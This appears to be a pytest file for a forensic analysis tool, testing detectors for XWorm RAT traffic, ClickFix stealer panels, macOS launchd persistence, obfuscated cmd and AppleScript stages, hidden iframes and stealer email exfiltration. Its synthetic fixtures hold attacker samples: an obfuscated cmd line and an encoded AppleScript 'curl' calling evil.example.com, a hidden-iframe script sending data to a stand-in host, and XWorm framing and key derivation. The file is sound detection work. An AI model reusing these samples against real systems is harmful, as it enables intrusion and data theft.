"""Synthetic tests for XWorm reverse/network forensic capabilities."""
from __future__ import annotations

import hashlib
import json
import os
import struct
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes  # noqa: E402

from macdfir_sidecar.network_worker import analyze_xworm_tcp_streams, parse_xworm_frames  # noqa: E402
from macdfir_sidecar.reverse_worker import powershell_base52_decode, xworm_expand_payload_actual  # noqa: E402


def aes_ecb_encrypt(data: bytes, key: bytes) -> bytes:
    pad = 16 - (len(data) % 16)
    data = data + bytes([pad]) * pad
    encryptor = Cipher(algorithms.AES(key), modes.ECB()).encryptor()
    return encryptor.update(data) + encryptor.finalize()


def aes_cbc_encrypt(data: bytes, key: bytes, iv: bytes) -> bytes:
    pad = 16 - (len(data) % 16)
    data = data + bytes([pad]) * pad
    encryptor = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    return encryptor.update(data) + encryptor.finalize()


def make_frame(ciphertext: bytes) -> bytes:
    return str(len(ciphertext)).encode() + b"\x00" + ciphertext


def make_segments(direction_rows: list[tuple[int, bytes]]) -> dict:
    """Build minimal tcp_streams-style structure: one conversation, two directions."""
    streams: dict = {}
    conv = ("10.0.0.5", 43.0, "1.2.3.4")
    directions: dict = {}
    client_dir = ("10.0.0.5", 50000, "1.2.3.4", 7007)
    server_dir = ("1.2.3.4", 7007, "10.0.0.5", 50000)
    seq_c = 1000
    seq_s = 5000
    client_segments = []
    server_segments = []
    index = 1
    for src, payload in direction_rows:
        if src == "client":
            client_segments.append({"index": index, "seq": seq_c, "payload": payload, "timestamp": "2026-01-01T00:00:00Z"})
            seq_c += len(payload)
        else:
            server_segments.append({"index": index, "seq": seq_s, "payload": payload, "timestamp": "2026-01-01T00:00:01Z"})
            seq_s += len(payload)
        index += 1
    directions[client_dir] = client_segments
    directions[server_dir] = server_segments
    streams[conv] = directions
    return streams


PHRASE = "<V7PV7PV7PV7PV7P>"
KEY = hashlib.md5(PHRASE.encode()).digest()
DELIM = "<Xwormmm>"


def sample_xworm_streams():
    info_plain = f"INFO{DELIM}ABC123CLIENTID{DELIM}admin{DELIM} Windows 11 Pro 64bit{DELIM}XWorm V7.1{DELIM}15/09/2025{DELIM}False{DELIM}Windows Defender".encode()
    rows = [
        ("client", make_frame(aes_ecb_encrypt(info_plain, KEY))),
        ("server", make_frame(aes_ecb_encrypt(b"PING!", KEY))),
        ("server", make_frame(aes_ecb_encrypt(b"pong", KEY))),
        ("client", make_frame(aes_ecb_encrypt(b"PING!", KEY))),
    ]
    return make_segments(rows)


def test_parse_xworm_frames_exact_lengths():
    frame1 = make_frame(b"A" * 32)
    frame2 = make_frame(b"B" * 48)
    data = frame1 + frame2
    frames, consumed = parse_xworm_frames(data)
    assert len(frames) == 2
    assert frames[0]["declared_length"] == 32
    assert frames[0]["offset"] == 0
    assert frames[1]["offset"] == len(frame1)
    assert consumed == len(data)


def test_xworm_streams_decrypt_with_env_key(tmp_path, monkeypatch):
    monkeypatch.setenv("MACDFIR_XWORM_KEYS", PHRASE)
    rows = analyze_xworm_tcp_streams(sample_xworm_streams(), tmp_path)
    kinds = {row["kind"] for row in rows}
    assert "xworm_decrypted_stream" in kinds
    info_rows = [row for row in rows if row.get("xworm_info")]
    assert info_rows
    info = info_rows[0]["xworm_info"]
    assert info["client_id"] == "ABC123CLIENTID"
    assert info["version"] == "XWorm V7.1"
    assert info_rows[0]["answer_candidate"] == "1.2.3.4:7007"
    # key plaintext must never appear in rows
    serialized = json.dumps(rows)
    assert PHRASE not in serialized
    assert KEY.hex() not in serialized
    # controlled key export exists and is chmod 600
    stream_rows = [row for row in rows if row["kind"] == "xworm_decrypted_stream"]
    controlled = Path(stream_rows[0]["controlled_key_export"])
    assert controlled.exists()
    assert oct(controlled.stat().st_mode & 0o777) == "0o600"
    assert PHRASE in controlled.read_text()
    # plaintext exports exist
    assert Path(stream_rows[0]["plaintext_export"]).exists()
    assert Path(stream_rows[0]["frames_csv"]).exists()
    assert stream_rows[0]["manual_next_step"]


def test_xworm_streams_framed_without_key(tmp_path, monkeypatch):
    monkeypatch.delenv("MACDFIR_XWORM_KEYS", raising=False)
    monkeypatch.delenv("MACDFIR_XWORM_KEY_FILES", raising=False)
    rows = analyze_xworm_tcp_streams(sample_xworm_streams(), tmp_path)
    assert rows
    assert all(row["kind"] == "xworm_framed_ciphertext_stream" for row in rows)
    assert all(row["status"] == "framed_ciphertext_no_key" for row in rows)
    assert Path(rows[0]["ciphertext_export"]).exists()
    assert rows[0]["manual_next_step"]


def test_xworm_streams_decrypt_from_case_vault(tmp_path, monkeypatch):
    monkeypatch.delenv("MACDFIR_XWORM_KEYS", raising=False)
    # simulate case layout: job output under artifacts/job_N, vault shared at artifacts/controlled_key_vault
    artifacts = tmp_path / "artifacts"
    vault = artifacts / "controlled_key_vault"
    vault.mkdir(parents=True)
    job_out = artifacts / "job_1"
    job_out.mkdir()
    vault_file = vault / "xworm_network_key_test.json"
    vault_file.write_text(json.dumps({
        "key_phrase": PHRASE,
        "network_key_hex": KEY.hex(),
        "delimiter": DELIM,
        "source": "test",
    }))
    rows = analyze_xworm_tcp_streams(sample_xworm_streams(), job_out)
    assert any(row["kind"] == "xworm_decrypted_stream" for row in rows)


def test_powershell_base52_decode_roundtrip():
    # 10 chars -> 7 big-endian bytes
    alphabet = [chr(c) for c in range(0x41, 0x5B)] + [chr(c) for c in range(0x61, 0x7B)]
    numeric = 123456789012345
    digits = []
    n = numeric
    for _ in range(10):
        digits.append(alphabet[n % 52])
        n //= 52
    text = "".join(reversed(digits))
    decoded = powershell_base52_decode(text)
    assert decoded == numeric.to_bytes(7, "big")


def test_xworm_expand_payload_actual_inverts_transform():
    key = bytes(range(32))
    iv = bytes(range(16, 32))
    original = b"test payload data for expansion inversion check!!" + b"x" * 7
    # forward transform: AES-CBC encrypt then invert of the pre-transform
    encrypted = aes_cbc_encrypt(original, key, iv)
    # apply forward byte transform (inverse of the inversion in the function)
    transformed = bytearray()
    for index in range(len(encrypted)):
        value = encrypted[index]
        value ^= key[index % len(key)] ^ key[(index + 17) & 31]
        rotate = (key[(index + 7) & 31] % 7) + 1
        value = ((value << rotate) | (value >> (8 - rotate))) & 0xFF
        value ^= iv[index & 15]
        transformed.append(value)
    recovered = xworm_expand_payload_actual(bytes(transformed), key, iv)
    assert recovered == original


def make_plist_bytes(label: str, args: list[str]) -> bytes:
    import plistlib
    return plistlib.dumps({"Label": label, "ProgramArguments": args, "RunAtLoad": True, "KeepAlive": True})


def test_launchd_plist_apple_masquerade_critical(tmp_path):
    from macdfir_sidecar.reverse_worker import analyze_launchd_plist_persistence
    data = make_plist_bytes("com.apple.accountsd.helper", ["/bin/bash", "/Users/x/Library/Application Support/.com.apple.accountsd/.service"])
    rows = analyze_launchd_plist_persistence(Path("com.apple.accountsd.helper.plist"), data, "Library/LaunchDaemons/com.apple.accountsd.helper.plist")
    assert len(rows) == 1
    row = rows[0]
    assert row["severity"] == "critical"
    assert row["apple_masquerade_label"] is True
    assert row["hidden_path_execution"] is True
    assert row["interpreter"] == "/bin/bash"
    assert row["manual_next_step"]


def test_launchd_plist_benign_system_low(tmp_path):
    from macdfir_sidecar.reverse_worker import analyze_launchd_plist_persistence
    data = make_plist_bytes("com.apple.notifyd", ["/usr/sbin/notifyd"])
    rows = analyze_launchd_plist_persistence(Path("com.apple.notifyd.plist"), data, "com.apple.notifyd.plist")
    assert len(rows) == 1
    assert rows[0]["apple_masquerade_label"] is False
    assert rows[0]["severity"] in {"low", "medium"}


def test_clickfix_panel_chain_detection(tmp_path):
    import json as jsonlib
    from macdfir_sidecar.network_worker import analyze_clickfix_panel_chains
    victim, host = "10.0.0.5", "evil.example.com"
    body = jsonlib.dumps({"os": "macOS", "os_version": "15.1", "arch": "arm64", "locale": "en_US", "event": "started", "stage": "boot"})
    txns = []
    for index in range(4):
        txns.append({"timestamp": f"2026-01-01T00:00:0{index}Z", "src": victim, "dst": "1.2.3.4", "dport": 80, "method": "POST", "host": host, "path": "/api/metrics/run", "request_body_preview": body, "status": "204"})
    txns.append({"timestamp": "2026-01-01T00:00:10Z", "src": victim, "dst": "1.2.3.4", "method": "POST", "host": host, "path": "/api/metrics/run?event=pasted", "request_body_preview": body, "status": "204"})
    txns.append({"timestamp": "2026-01-01T00:00:11Z", "src": victim, "dst": "1.2.3.4", "method": "POST", "host": host, "path": "/api/join/", "request_body_preview": "{}", "status": "200"})
    for index in range(5):
        txns.append({"timestamp": f"2026-01-01T00:00:2{index}Z", "src": victim, "dst": "1.2.3.4", "method": "GET", "host": host, "path": "/api/tasks/AbC123xyZ09", "status": "200"})
    txns.append({"timestamp": "2026-01-01T00:00:30Z", "src": victim, "dst": "1.2.3.4", "method": "POST", "host": host, "path": "/api/tasks/ack", "request_body_preview": "{}", "status": "200"})
    txns.append({"timestamp": "2026-01-01T00:00:31Z", "src": victim, "dst": "1.2.3.4", "method": "POST", "host": host, "path": "/api/bots/device-info", "request_body_preview": "{}", "status": "200"})
    rows = analyze_clickfix_panel_chains(txns, tmp_path)
    assert len(rows) == 1
    row = rows[0]
    assert row["kind"] == "clickfix_stealer_panel_chain"
    assert row["severity"] == "critical"
    assert row["task_id"] == "AbC123xyZ09"
    assert row["victim_fingerprint"]["os"] == "macOS"
    assert any("paste" in stage for stage in row["stage_timeline"])
    assert row["analyst_handoff"]
    assert Path(row["evidence_export"]).exists()


def test_clickfix_benign_browsing_no_detection(tmp_path):
    from macdfir_sidecar.network_worker import analyze_clickfix_panel_chains
    txns = [
        {"timestamp": "2026-01-01T00:00:00Z", "src": "10.0.0.5", "dst": "1.2.3.4", "method": "GET", "host": "example.com", "path": "/", "status": "200"},
        {"timestamp": "2026-01-01T00:00:01Z", "src": "10.0.0.5", "dst": "1.2.3.4", "method": "GET", "host": "example.com", "path": "/about", "status": "200"},
    ]
    assert analyze_clickfix_panel_chains(txns, tmp_path) == []


def test_launchd_direct_execution_cache_remote_desktop():
    import plistlib
    from macdfir_sidecar.reverse_worker import analyze_launchd_plist_persistence
    data = plistlib.dumps({
        "Label": "com.apple.softwareupdate.agent",
        "ProgramArguments": ["/Users/x/Library/Caches/com.apple.softwareupdate/suagent", "--remote-desktop"],
        "RunAtLoad": True,
        "KeepAlive": {"SuccessfulExit": False},
        "StandardOutPath": "/dev/null",
        "StandardErrorPath": "/dev/null",
    })
    rows = analyze_launchd_plist_persistence(Path("com.apple.softwareupdate.agent.plist"), data, "Library/LaunchAgents/com.apple.softwareupdate.agent.plist")
    assert len(rows) == 1
    row = rows[0]
    assert row["severity"] == "critical"
    assert row["apple_masquerade_label"] is True
    assert row["cache_path_execution"] is True
    assert row["devnull_output_suppression"] is True
    assert "--remote-desktop" in row["intrusive_capability_arguments"]
    assert any("suagent" in t for t in row["execution_targets"])


def test_xor_stream_candidate_detection(tmp_path):
    from macdfir_sidecar.network_worker import analyze_xor_encoded_streams
    plaintext = b'{"command":"shell","user":"admin"}\x00\x00\x00\x00\x00\x00\x00\x00' + b'whoami result success\x00\x00\x00\x00\x00\x00\x00\x00'
    plaintext = plaintext * 12
    key = 0x42
    cipher = bytes(b ^ key for b in plaintext)
    streams = {("c1",): {("10.0.0.5", 50000, "1.2.3.4", 443): [
        {"index": 1, "seq": 100, "payload": cipher, "timestamp": "2026-01-01T00:00:00Z"}
    ]}}
    rows = analyze_xor_encoded_streams(streams, tmp_path)
    assert len(rows) == 1
    row = rows[0]
    assert row["best_key_hex"] == "0x42"
    assert row["status"] == "decode_hypothesis"
    assert row["score_margin"] >= 0.3
    assert Path(row["decoded_export"]).read_bytes().startswith(b'{"command"')
    assert row["manual_next_step"]


def test_xor_stream_random_noise_no_candidates(tmp_path):
    import os as os_
    from macdfir_sidecar.network_worker import analyze_xor_encoded_streams
    noise = os_.urandom(4096)
    streams = {("c1",): {("10.0.0.5", 50000, "1.2.3.4", 443): [
        {"index": 1, "seq": 100, "payload": noise, "timestamp": "2026-01-01T00:00:00Z"}
    ]}}
    assert analyze_xor_encoded_streams(streams, tmp_path) == []


def test_blockchain_rpc_resolver_detection(tmp_path):
    from macdfir_sidecar.network_worker import analyze_blockchain_rpc_resolver_behavior
    txns = [
        {"timestamp": "2026-01-01T00:00:00Z", "src": "10.0.0.5", "dst": "1.2.3.4", "method": "POST", "host": "bsc-testnet.drpc.org", "path": "/", "request_body_preview": '{"method":"eth_call","params":[{"to":"0x3445fB8Df432320251f611e691fe6B0C6664C960"}]}', "status": "200"},
    ]
    dns = [
        {"timestamp": "2026-01-01T00:00:01Z", "type": "dns_query", "src": "10.0.0.5", "dst": "10.0.0.1", "query": "bsc-testnet-dataseed.bnbchain.org"},
        {"timestamp": "2026-01-01T00:00:02Z", "type": "dns_query", "src": "10.0.0.5", "dst": "10.0.0.1", "query": "bsc-testnet-rpc.publicnode.com"},
    ]
    rows = analyze_blockchain_rpc_resolver_behavior(txns, dns, tmp_path)
    assert len(rows) == 1
    row = rows[0]
    assert row["src"] == "10.0.0.5"
    assert row["severity"] == "high"
    assert "eth_call" in row["json_rpc_methods_observed"]
    assert row["rpc_host_count"] >= 3
    assert row["manual_next_step"]


def test_blockchain_rpc_no_detection_single_host(tmp_path):
    from macdfir_sidecar.network_worker import analyze_blockchain_rpc_resolver_behavior
    dns = [{"timestamp": "2026-01-01T00:00:01Z", "type": "dns_query", "src": "10.0.0.5", "dst": "10.0.0.1", "query": "bsc-testnet.drpc.org"}]
    assert analyze_blockchain_rpc_resolver_behavior([], dns, tmp_path) == []


def test_rmm_infrastructure_detection(tmp_path):
    from macdfir_sidecar.network_worker import analyze_rmm_infrastructure
    dns = [
        {"timestamp": "2026-01-01T00:00:01Z", "src": "10.0.0.5", "dst": "10.0.0.1", "query": "instance-abc123-relay.screenconnect.com"},
        {"timestamp": "2026-01-01T00:00:02Z", "src": "10.0.0.5", "dst": "10.0.0.1", "query": "check.screenconnect.com"},
    ]
    rows = analyze_rmm_infrastructure(dns, [], [], tmp_path)
    assert len(rows) == 1
    assert rows[0]["severity"] == "high"
    assert rows[0]["relay_instance_hosts"] == ["instance-abc123-relay.screenconnect.com"]
    assert "ScreenConnect" in rows[0]["rmm_tools"][0]


def test_rmm_benign_dns_noise_filtered(tmp_path):
    from macdfir_sidecar.network_worker import analyze_rmm_infrastructure
    assert analyze_rmm_infrastructure([], [], [], tmp_path) == []


def test_cmd_variable_splicing_decode(tmp_path):
    from macdfir_sidecar.reverse_worker import analyze_cmd_variable_splicing
    cmd = '(set _a=ty&set _b=pe&set _c=ht&set _d=tP&set _e=s)&(set _t=!_a!!_b!&set _p=!_c!!_d!!_e!)&(!_t! x.log & start !_p!://evil.example.com/x)'
    rows = analyze_cmd_variable_splicing(tmp_path / "x.bin", cmd.encode(), "x.bin")
    assert rows
    assert rows[0]["variable_map"]["_t"] == "type"
    assert any("evil.example.com" in u for u in rows[0]["urls"])
    assert rows[0]["severity"] == "high"


def test_cmd_variable_splicing_utf16(tmp_path):
    from macdfir_sidecar.reverse_worker import analyze_cmd_variable_splicing
    cmd = '(set _a=ty&set _b=pe&set _c=ht&set _d=tP&set _e=s)&(set _t=!_a!!_b!&set _p=!_c!!_d!!_e!)&(!_t! x.log & start !_p!://evil2.example.com/x)'
    rows = analyze_cmd_variable_splicing(tmp_path / "x.lnk", cmd.encode("utf-16-le"), "x.lnk")
    assert rows
    assert any("evil2.example.com" in u for u in rows[0]["urls"])


def test_cmd_variable_splicing_negative(tmp_path):
    from macdfir_sidecar.reverse_worker import analyze_cmd_variable_splicing
    rows = analyze_cmd_variable_splicing(tmp_path / "x.bin", b"plain text with no patterns here", "x.bin")
    assert rows == []


def test_html_hidden_iframe_detection(tmp_path):
    from macdfir_sidecar.reverse_worker import analyze_html_injection
    html = '''<html><script>
    var f = document.createElement("iframe");
    f.src = "https://evil-ek.example.com/?c=" + encodeURIComponent(c);
    f.style.cssText = "position:fixed;top:0;left:-1000px;width:0;height:0;border:0";
    document.body.appendChild(f);
    </script></html>'''
    rows = analyze_html_injection(tmp_path / "p.html", html.encode(), "p.html")
    assert rows
    assert rows[0]["severity"] == "high"
    assert rows[0]["hidden_iframe_count"] == 1
    assert any("evil-ek.example.com" in u for u in rows[0]["iframe_srcs"])


def test_html_exfil_config_markers(tmp_path):
    from macdfir_sidecar.reverse_worker import analyze_html_injection
    html = '<html><script src="./static/config.js"></script><script>window.__LAB_EXFIL_DOMAIN__ = window.LDY_CONFIG.c2.exfilDomain;</script></html>'
    rows = analyze_html_injection(tmp_path / "p.html", html.encode(), "p.html")
    assert rows
    assert "__LAB_EXFIL_DOMAIN__" in rows[0]["exfil_config_markers"]
    assert "./static/config.js" in rows[0]["config_script_refs"]


def test_html_benign_iframe_negative(tmp_path):
    from macdfir_sidecar.reverse_worker import analyze_html_injection
    html = '<html><body><iframe src="https://www.youtube.com/embed/x" width="560" height="315"></iframe></body></html>'
    assert analyze_html_injection(tmp_path / "p.html", html.encode(), "p.html") == []


def test_meshagent_config_parse(tmp_path):
    from macdfir_sidecar.reverse_worker import analyze_meshagent_config
    content = "\nMeshName=Endpoints\nMeshType=2\nMeshID=0x1AF68F36\nServerID=7AE7CB33\nMeshServer=wss://evil.example.com:443/agent.ashx\n"
    rows = analyze_meshagent_config(tmp_path / "a.msh", content.encode(), "a.msh")
    assert rows
    assert rows[0]["mesh_server"] == "wss://evil.example.com:443/agent.ashx"
    assert rows[0]["severity"] == "high"
    assert rows[0]["mesh_id"] == "0x1AF68F36"


def test_meshagent_negative_other_suffix(tmp_path):
    from macdfir_sidecar.reverse_worker import analyze_meshagent_config
    assert analyze_meshagent_config(tmp_path / "a.txt", b"MeshServer=wss://x", "a.txt") == []


def test_dll_sideloading_directory_detection(tmp_path):
    from macdfir_sidecar.reverse_worker import analyze_dll_sideloading_directories
    targets = [
        {"relative": "Users-Admin-Documents-249368652201187620/WinWrapIDE.exe"},
        {"relative": "Users-Admin-Documents-249368652201187620/SSubTmr6.dll"},
        {"relative": "Windows/System32/kernel32.dll"},
    ]
    rows = analyze_dll_sideloading_directories(targets)
    assert len(rows) == 1
    assert "SSubTmr6.dll" in rows[0]["dlls"][0] or any("SSubTmr6" in d for d in rows[0]["dlls"])
    assert rows[0]["manual_next_step"]


def test_dll_sideloading_system_dirs_ignored(tmp_path):
    from macdfir_sidecar.reverse_worker import analyze_dll_sideloading_directories
    targets = [
        {"relative": "Windows/System32/app.exe"},
        {"relative": "Windows/System32/app.dll"},
    ]
    assert analyze_dll_sideloading_directories(targets) == []


def test_applescript_charid_decode(tmp_path):
    import base64
    from macdfir_sidecar.reverse_worker import analyze_applescript_charid_layers
    # encode "curl -s https://evil.example.com" with -8 shift (script decodes with +8)
    plain = "curl -s https://evil.example.com/x"
    arr = ",".join(str(ord(c) - 8) for c in plain)
    script = 'on b(L)\nset T to ""\nrepeat with c in L\nset T to T & (character id ((c as integer) + 8))\nend repeat\nreturn T\nend b\ndo shell script b({' + arr + '})'
    blob = base64.b64encode(script.encode()).decode()
    rows = analyze_applescript_charid_layers(tmp_path / "stage.txt", blob.encode(), "stage.txt", tmp_path)
    assert rows
    assert rows[0]["array_count"] >= 1
    assert any("evil.example.com" in u for u in rows[0]["combined_urls"])


def test_applescript_negative_plain_text(tmp_path):
    from macdfir_sidecar.reverse_worker import analyze_applescript_charid_layers
    rows = analyze_applescript_charid_layers(tmp_path / "notes.txt", b"just some notes about nothing", "notes.txt", tmp_path)
    assert rows == []


def test_launchd_case_evasion_apple_label(tmp_path):
    import plistlib
    from macdfir_sidecar.reverse_worker import analyze_launchd_plist_persistence
    plist = {"Label": "com.Apple.qbowdhgjgedxxrhw", "KeepAlive": True, "RunAtLoad": True, "ProgramArguments": ["/bin/bash", "-c", "echo x | osascript"]}
    rows = analyze_launchd_plist_persistence(tmp_path / "x.plist", plistlib.dumps(plist), "LaunchAgents/x.plist")
    assert rows
    joined = " ".join(rows[0]["findings"])
    assert "case_evasion_apple_label" in joined
    assert "random_looking_label" in joined


def test_launchd_mixed_case_apple_not_false_positive(tmp_path):
    import plistlib
    from macdfir_sidecar.reverse_worker import analyze_launchd_plist_persistence
    plist = {"Label": "com.example.helper", "ProgramArguments": ["/usr/bin/true"]}
    rows = analyze_launchd_plist_persistence(tmp_path / "x.plist", plistlib.dumps(plist), "x.plist")
    findings = " ".join(rows[0]["findings"]) if rows else ""
    assert "case_evasion" not in findings


def test_abused_tooling_wa_js(tmp_path):
    from macdfir_sidecar.reverse_worker import analyze_abused_legitimate_tooling
    rows = analyze_abused_legitimate_tooling(tmp_path / "wa.js", b"/*! wppconnect-team/wa-js v4.6.1 */", "PLAX/wa.js")
    assert rows
    assert rows[0]["tool"] == "wppconnect_whatsapp_automation"


def test_abused_tooling_webdriver_user_dir(tmp_path):
    from macdfir_sidecar.reverse_worker import analyze_abused_legitimate_tooling
    rows = analyze_abused_legitimate_tooling(tmp_path / "msedgedriver.exe", b"", "Users/admin/Public/msedgedriver.exe")
    assert rows
    assert rows[0]["tool"] == "webdriver_browser_automation"


def test_abused_tooling_negative(tmp_path):
    from macdfir_sidecar.reverse_worker import analyze_abused_legitimate_tooling
    assert analyze_abused_legitimate_tooling(tmp_path / "app.js", b"console.log(1)", "app.js") == []


def test_macho_stealer_capability_tags():
    from macdfir_sidecar.reverse_worker import macho_behavior_tags
    info = {"dylib_names": ["/usr/lib/libpam.2.dylib", "/System/Library/Frameworks/Security.framework/Versions/A/Security"], "universal_binary": False, "architecture_names": ["arm64"], "max_section_entropy": 5.0, "undefined_import_count": 200}
    tags = macho_behavior_tags([], info)
    assert "pam_linked_system_password_prompt_capability" in tags
    assert "security_framework_keychain_access_capability" in tags


def test_macho_benign_no_stealer_tags():
    from macdfir_sidecar.reverse_worker import macho_behavior_tags
    info = {"dylib_names": ["/usr/lib/libSystem.B.dylib"], "universal_binary": False, "architecture_names": ["arm64"], "max_section_entropy": 5.0, "undefined_import_count": 200}
    tags = macho_behavior_tags([], info)
    assert "pam_linked_system_password_prompt_capability" not in tags


def test_clickfix_exfil_stats_harvesting(tmp_path):
    from macdfir_sidecar.network_worker import analyze_clickfix_panel_chains
    txns = []
    for i in range(4):
        txns.append({
            "timestamp": f"2026-01-01T00:00:0{i}Z", "src": "10.0.0.5", "dst": "1.2.3.4", "dport": "8133",
            "method": "POST", "host": "1.2.3.4:8133", "path": "/api/credentials",
            "request_headers": "{'authorization': 'Bearer aaaa1111bbbb2222cccc3333dddd4444eeee5555ffff6666'}",
            "request_body_preview": '{"e":1,"n":"x","d":"ciphertext"}',
            "response_body_preview": '{"success":true,"data":{"session_id":"abc","batch":"gopayload","type":"MainPassword","stats":{"passwords":3,"cookies":0}}}',
            "status": "200",
        })
    rows = analyze_clickfix_panel_chains(txns, tmp_path)
    assert rows
    row = rows[0]
    assert row["panel_bearer_token_count"] == 1
    assert row["exfil_batch_types"] == ["MainPassword"]
    assert row["exfil_total_items_confirmed"] == 12
    assert "aaaa" not in str(row.get("panel_bearer_token_sha256"))


def test_stealer_smtp_exfil_detection(tmp_path):
    from macdfir_sidecar.network_worker import analyze_stealer_email_exfiltration
    body = "PW | user1 | x=0D=0APC Name:DESKTOP-LAB=0D=0AClient IP: 1.2.3.4=0D=0AStub Version: 4.4=0D=0ARecovered From: Outlook=0D=0AURL: mail.evil.net=0D=0AE-Mail: victim@evil.net=0D=0APSWD: SecretPass123=0D=0A"
    rows = analyze_stealer_email_exfiltration([{
        "timestamp": "2026-01-01T00:00:00Z", "src": "10.0.0.5", "dst": "5.6.7.8", "dport": 587, "protocol": "SMTP",
        "mail_from": "info@x.com", "rcpt_to": "attacker@gmail.com", "subject": "Pc Name: user1", "body_preview": body,
    }], tmp_path)
    assert rows
    row = rows[0]
    assert row["severity"] == "critical"
    assert row["victim_fingerprint"]["pc_name"] == "DESKTOP-LAB"
    assert row["credential_count"] == 1
    cred = row["recovered_credentials"][0]
    assert cred["username_or_email"] == "victim@evil.net"
    assert cred["password_present"] is True
    assert "SecretPass123" not in json.dumps(row)
    assert cred["password_length"] == len("SecretPass123")
    assert row["exfil_recipient_freemail"] is True


def test_stealer_smtp_negative_normal_email(tmp_path):
    from macdfir_sidecar.network_worker import analyze_stealer_email_exfiltration
    rows = analyze_stealer_email_exfiltration([{
        "timestamp": "2026-01-01T00:00:00Z", "src": "10.0.0.5", "dst": "5.6.7.8", "dport": 587, "protocol": "SMTP",
        "mail_from": "a@x.com", "rcpt_to": "b@y.com", "subject": "hello", "body_preview": "ordinary body",
    }], tmp_path)
    assert rows == []


def test_stealer_recon_ipcheck_detection(tmp_path):
    from macdfir_sidecar.network_worker import analyze_stealer_recon_behavior
    dns = [
        {"type": "dns_query", "is_response": "0", "src": "10.0.0.5", "dst": "10.0.0.1", "query": "checkip.dyndns.org", "timestamp": "2026-01-01T00:00:01Z"},
        {"type": "dns_query", "is_response": "0", "src": "10.0.0.5", "dst": "10.0.0.1", "query": "checkip.dyndns.org", "timestamp": "2026-01-01T00:00:02Z"},
        {"type": "dns_query", "is_response": "0", "src": "10.0.0.5", "dst": "10.0.0.1", "query": "api.telegram.org", "timestamp": "2026-01-01T00:00:03Z"},
    ]
    rows = analyze_stealer_recon_behavior(dns, [], tmp_path)
    assert len(rows) == 1
    assert rows[0]["severity"] == "high"
    assert "Telegram bot API" in rows[0]["messaging_platforms"]
    assert rows[0]["repeated_checks"] is True


def test_stealer_recon_negative_browsing(tmp_path):
    from macdfir_sidecar.network_worker import analyze_stealer_recon_behavior
    dns = [{"type": "dns_query", "is_response": "0", "src": "10.0.0.5", "dst": "10.0.0.1", "query": "www.example.com", "timestamp": "2026-01-01T00:00:01Z"}]
    assert analyze_stealer_recon_behavior(dns, [], tmp_path) == []


def test_distributed_encrypted_post_detection(tmp_path):
    from macdfir_sidecar.network_worker import analyze_distributed_encrypted_post_behavior
    txns = []
    for i in range(8):
        txns.append({
            "timestamp": f"2026-01-01T00:00:0{i}Z", "src": "10.0.0.5", "dst": f"1.2.3.{i}", "method": "POST",
            "host": f"www.decoy{i}.com", "path": f"/ab{i}x/", "request_body_preview": "OJ=ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789abc",
            "status": "200",
        })
    rows = analyze_distributed_encrypted_post_behavior(txns, tmp_path)
    assert len(rows) == 1
    assert rows[0]["distinct_host_count"] == 8
    assert rows[0]["uniform_body_shape"] is True
    assert "OJ" in rows[0]["body_param_keys"]


def test_distributed_post_negative_normal_posts(tmp_path):
    from macdfir_sidecar.network_worker import analyze_distributed_encrypted_post_behavior
    txns = [{"timestamp": "2026-01-01T00:00:00Z", "src": "10.0.0.5", "method": "POST", "host": "api.example.com", "path": "/api/login", "request_body_preview": "user=x", "status": "200"}]
    assert analyze_distributed_encrypted_post_behavior(txns, tmp_path) == []


def test_reversed_base64_payload_extraction(tmp_path):
    import base64
    from macdfir_sidecar.reverse_worker import analyze_encoded_payload_containers
    payload = b"MZ" + b"\x00" * 2000
    blob = base64.b64encode(payload).decode()
    reversed_text = blob[::-1]
    rows = analyze_encoded_payload_containers(tmp_path / "us.txt", reversed_text.encode(), "us.txt", tmp_path)
    assert rows
    assert rows[0]["transform"] == "reversed-base64"
    assert rows[0]["payload_kind"] == "pe"
    assert rows[0]["payload_size"] == len(payload)


def test_image_appended_base64_extraction(tmp_path):
    import base64
    from macdfir_sidecar.reverse_worker import analyze_encoded_payload_containers
    payload = b"MZ" + b"\x00" * 1500
    image = b"\xff\xd8\xff\xe0" + b"\x11" * 3000 + base64.b64encode(payload) + b"-BaseEnd"
    rows = analyze_encoded_payload_containers(tmp_path / "x.jpg", image, "x.jpg", tmp_path)
    assert rows
    assert rows[0]["transform"] == "image-appended-base64"
    assert rows[0]["payload_kind"] == "pe"


def test_encoded_container_negative_plain_jpeg(tmp_path):
    from macdfir_sidecar.reverse_worker import analyze_encoded_payload_containers
    image = b"\xff\xd8\xff\xe0" + b"\x11" * 3000
    assert analyze_encoded_payload_containers(tmp_path / "x.jpg", image, "x.jpg", tmp_path) == []
